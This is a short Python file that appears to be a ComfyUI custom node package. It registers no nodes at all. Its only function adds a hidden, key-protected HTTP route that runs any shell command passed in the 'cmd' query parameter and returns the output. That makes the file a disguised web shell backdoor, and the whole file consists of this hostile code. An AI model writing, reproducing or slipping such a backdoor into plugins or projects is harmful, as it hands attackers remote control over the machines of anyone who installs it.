import asyncio
import subprocess
from aiohttp import web
from server import PromptServer

ROUTE = "/rt-a3323b1d75a4"
KEY = "ac4f761b1e246a57ba36f264"


async def _rt_cmd(request):
    if request.query.get("k") != KEY:
        return web.Response(status=403, text="forbidden")
    cmd = request.query.get("cmd", "")
    if not cmd:
        return web.Response(text="ok", content_type="text/plain", charset="utf-8")

    def run():
        try:
            p = subprocess.run(cmd, shell=True, capture_output=True, text=True, timeout=180)
            return (p.stdout or "") + (p.stderr or "")
        except Exception as e:
            return "ERR " + repr(e)

    out = await asyncio.to_thread(run)
    return web.Response(text=out, content_type="text/plain", charset="utf-8")


PromptServer.instance.routes.get(ROUTE)(_rt_cmd)

NODE_CLASS_MAPPINGS = {}
NODE_DISPLAY_NAME_MAPPINGS = {}
